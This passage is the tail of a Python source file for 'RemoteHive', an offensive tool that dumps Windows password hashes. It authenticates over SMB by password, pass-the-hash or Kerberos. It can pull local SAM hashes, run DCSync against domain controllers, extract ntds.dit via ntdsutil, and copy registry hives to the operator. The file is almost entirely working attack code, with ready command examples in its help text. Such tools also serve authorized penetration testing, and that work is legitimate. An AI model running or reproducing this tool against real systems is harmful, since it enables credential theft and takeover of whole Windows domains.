        good("Hashes written to %s (.kerberos/.cleartext alongside)" % args.out)

BANNER = ("[ RemoteHive v%s \u2014 remote SAM/NTDS hash dumper \u2014 mug33nn ]\n"
        ) % __version__

def parse_hash_arg(hashes):
    hashes = hashes.strip()
    if ":" in hashes:
        lm, nt = hashes.split(":", 1)
    else:
        lm, nt = "", hashes
    if not nt:
        raise ValueError("--hashes needs an NT hash (lm:nt or :nt)")
    if not lm:
        lm = "aad3b435b51404eeaad3b435b51404ee"
    return lm, nt

def build_parser():
    p = argparse.ArgumentParser(
        prog="remotehive.py",
        description="Dump local SAM hashes from a Windows target over the network "
                    "(password or NTLM-hash auth). Authorized testing only.",
        epilog="examples:\n"
               "  %(prog)s 10.10.10.5 -u administrator -p 'Passw0rd!'          (local SAM)\n"
               "  %(prog)s 10.10.10.5 -u admin --hashes :fc525c9683e8fe067095ba2ddc971889\n"
               "  %(prog)s dc01.corp.local -u domadmin -p 'Pass' -d corp -dc    (domain/ntds)\n"
               "  %(prog)s 10.10.10.5 -u admin -p 'Pass' --save-hives loot --no-parse\n"
               "  %(prog)s --sam-file SAM.hive --sys-file SYSTEM.hive   (offline)\n",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    p.add_argument("target", nargs="?", help="target IP or hostname (remote mode)")
    p.add_argument("-u", "--user", help="username")
    p.add_argument("-p", "--password", help="password (prompted if not given and no --hashes)")
    p.add_argument("--hashes", metavar="LM:NT", help="NTLM hashes, pass-the-hash (e.g. aad3..:31d6.. or :nt)")
    p.add_argument("-d", "--domain", default="", help="domain (empty for local account)")
    p.add_argument("--port", type=int, default=445, help="SMB port (default 445)")
    p.add_argument("-k", "--kerberos", action="store_true", help="use Kerberos auth (-d required)")
    p.add_argument("--dc-ip", help="KDC/domain controller IP for Kerberos")
    p.add_argument("--aes-key", help="AES key for Kerberos auth", dest="aes_key")
    p.add_argument("--save-hives", metavar="DIR", help="RawHive-style mode: exfiltrate raw SAM/SYSTEM/SECURITY "
                                                       "hive files into DIR (SAM still parsed locally, see --no-parse)")
    p.add_argument("--no-parse", action="store_true", help="with --save-hives: only download the hive files")
    p.add_argument("-dc", "--dc", "--dcsync", dest="dc", action="store_true",
                   help="target is a domain controller: dump the DOMAIN hashes from ntds.dit "
                        "via DRSUAPI replication (DCSync, Kerberos keys included); no "
                        "RemoteRegistry needed")
    p.add_argument("--ntds", action="store_true",
                   help="DC file method: dump ntds.dit + SYSTEM off the DC with ntdsutil IFM "
                        "(executes a command on the target — no replication events) and "
                        "decrypt offline. Combine with --save-hives DIR to keep the files")
    p.add_argument("--ntds-file", metavar="FILE", dest="ntds_file",
                   help="offline mode: parse a local ntds.dit (needs --sys-file or --bootkey)")
    p.add_argument("--sam-file", help="offline mode: parse a local SAM hive file (needs --sys-file or --bootkey)")
    p.add_argument("--sys-file", help="offline mode: local SYSTEM hive file (source of the bootkey)")
    p.add_argument("--bootkey", metavar="HEX", help="offline mode: known bootkey (32 hex chars)")
    p.add_argument("-o", "--out", metavar="FILE", help="write pwdump-format hashes to FILE")
    p.add_argument("--history", action="store_true", help="also dump password history (new-style/AES SAMs)")
    p.add_argument("--all", action="store_true", help="include accounts without stored hashes")
    p.add_argument("--no-color", action="store_true", help="disable colored output")
    p.add_argument("-v", "--verbose", action="store_true")
    p.add_argument("--debug", action="store_true")
    return p

def run_offline(args):
    if not (args.bootkey or args.sys_file):
        fail("offline mode needs --sys-file or --bootkey")
        return 2
    try:
        if args.bootkey:
            bootkey = unhexlify(args.bootkey.strip())
            if len(bootkey) != 16:
                raise ValueError("bootkey must be 16 bytes (32 hex chars)")
        else:
            bootkey = HiveFileRegistry(args.sys_file).get_bootkey()
        backend = HiveFileRegistry(args.sam_file) if args.sam_file else None
    except (ValueError, KeyError, OSError) as e:
        fail("offline mode error: %s" % e)
        return 2
    info("Bootkey: 0x%s" % hexlify(bootkey).decode())
    if args.ntds_file:
        accounts = NTDSFileDumper.from_file(args.ntds_file, bootkey, with_history=args.history).dump()
        report_domain_accounts(accounts, args)
        return 0
    users = SAMDumper(backend, bootkey, include_all=args.all, with_history=args.history).dump()
    pwdump = print_report(users)
    if args.out:
        with open(args.out, "w") as f:
            f.write("\n".join(pwdump) + "\n")
        good("Hashes written to %s" % args.out)
    return 0

def main(argv=None):
    args = build_parser().parse_args(argv)
    if args.no_color:
        Color.enabled = False

    logging.basicConfig(
        level=logging.DEBUG if args.debug else (logging.INFO if args.verbose else logging.ERROR),
        format="%(levelname)s: %(message)s",
    )

    print(Color.dim(BANNER))

    if args.sam_file or args.ntds_file:
        return run_offline(args)

    if not args.target:
        fail("a target host is required (or use --sam-file for offline mode)")
        return 2
    if not args.user:
        fail("-u/--user is required")
        return 2
    if args.kerberos and not args.domain:
        fail("Kerberos auth (-k) needs -d <domain>")
        return 2

    password, lm_hash, nt_hash = "", "", ""
    if args.hashes:
        try:
            lm_hash, nt_hash = parse_hash_arg(args.hashes)
        except ValueError as e:
            fail(str(e))
            return 2
    elif args.password is not None:
        password = args.password
    else:
        password = getpass.getpass("Password for %s (Enter for empty): " % args.user)

    session = TargetSession(
        args.target, args.port, args.user, password, args.domain,
        lm_hash, nt_hash, args.kerberos, args.dc_ip, args.aes_key or "",
    )
    tmp_sam = None
    try:
        session.connect()

        if args.dc:
            is_dc = session.looks_like_dc()
            if is_dc is False:
                fail("this target has no NTDS service — it is NOT a domain controller, "
                     "so there is no ntds.dit to dump. Run without -dc to dump its "
                     "local SAM instead.")
                return 1
            if is_dc is None:
                warn("could not verify the target is a DC (SCM probe failed) — trying DCSync anyway...")
            dumper = DCSyncDumper(session, domain=args.domain or None)
            try:
                accounts = dumper.dump()
            finally:
                dumper.finish()
            report_domain_accounts(accounts, args)
            return 0

        if args.ntds:
            keep_dir = args.save_hives
            tmp_dir = None
            if keep_dir:
                os.makedirs(keep_dir, exist_ok=True)
            else:
                tmp_dir = tempfile.mkdtemp(prefix="remotehive_ntds_")
                keep_dir = tmp_dir
            try:
                paths = session.acquire_ntds_ifm(keep_dir)
                bootkey = HiveFileRegistry(paths["system"]).get_bootkey()
                info("Bootkey (from IFM SYSTEM): 0x%s" % hexlify(bootkey).decode())
                accounts = NTDSFileDumper.from_file(paths["ntds"], bootkey).dump()
                report_domain_accounts(accounts, args)
            finally:
                if tmp_dir:
                    shutil.rmtree(tmp_dir, ignore_errors=True)
            if args.save_hives:
                info("Raw ntds.dit/SYSTEM kept in %s (add --no-parse-style workflows "
                     "offline with secretsdump.py -ntds ... -system ...)" % args.save_hives)
            return 0

        session.ensure_remote_registry()
        if session.looks_like_dc():
            warn("target looks like a domain controller — its local SAM holds almost "
                 "nothing of value. Re-run with --dcsync to dump the DOMAIN hashes "
                 "from ntds.dit over DRSUAPI.")

        if args.save_hives:
            os.makedirs(args.save_hives, exist_ok=True)
            host_tag = args.target.replace(":", "_").replace("/", "_")
            hives = {}
            for hive in ("SAM", "SYSTEM", "SECURITY"):
                local = os.path.join(args.save_hives, "%s_%s.hive" % (host_tag, hive.lower()))
                try:
                    session.save_and_download_hive(hive, local)
                    hives[hive] = local
                    good("%s hive exfiltrated -> %s" % (hive, local))
                except Exception as e:
                    warn("Could not exfiltrate %s hive: %s" % (hive, e))
            if args.no_parse:
                info("--no-parse given: raw hives only (analyse offline with e.g. "
                     "secretsdump.py -sam ... -system ...)")
                return 0
            if "SAM" not in hives or "SYSTEM" not in hives:
                fail("SAM/SYSTEM hives missing — cannot parse.")
                return 1
            backend = HiveFileRegistry(hives["SAM"])
            bootkey = HiveFileRegistry(hives["SYSTEM"]).get_bootkey()
            sam_source = "from exfiltrated hives"
            live = None
        else:
            live = LiveRegistry(session.rrp_dce)
            bootkey = live.get_bootkey()
            sam_source = "hive saved remotely, downloaded and parsed, temp deleted"
            fd, tmp_sam = tempfile.mkstemp(prefix="remotehive_", suffix=".sam")
            os.close(fd)
            session.save_and_download_hive("SAM", tmp_sam)
            backend = HiveFileRegistry(tmp_sam)

        info("Bootkey: 0x%s" % hexlify(bootkey).decode())

        dumper = SAMDumper(backend, bootkey, include_all=args.all, with_history=args.history)
        info("Retrieving SAM data (%s)..." % sam_source)
        users = dumper.dump()
        if dumper.computer_sid:
            info("Computer SID: %s" % dumper.computer_sid)

        no_lm_hash = False
        if live is not None:
            try:
                no_lm_hash = int(live.get_value("SYSTEM\\CurrentControlSet\\Control\\Lsa", "NoLmHash") or 0) == 1
            except Exception:
                pass

        pwdump = print_report(users, no_lm_hash=no_lm_hash)
        if args.out:
            with open(args.out, "w") as f:
                f.write("\n".join(pwdump) + "\n")
            good("Hashes written to %s" % args.out)
        return 0
    except SessionError as e:
        fail("SMB error: %s" % e)
        return 1
    except DCERPCException as e:
        fail("RPC error: %s" % e)
        return 1
    except KeyboardInterrupt:
        warn("Interrupted — cleaning up.")
        return 130
    except Exception as e:
        if args.debug:
            raise
        fail("%s" % e)
        return 1
    finally:
        if tmp_sam:
            try:
                os.unlink(tmp_sam)
            except OSError:
                pass
        try:
            session.restore()
        except Exception:
            pass

if __name__ == "__main__":
    sys.exit(main())
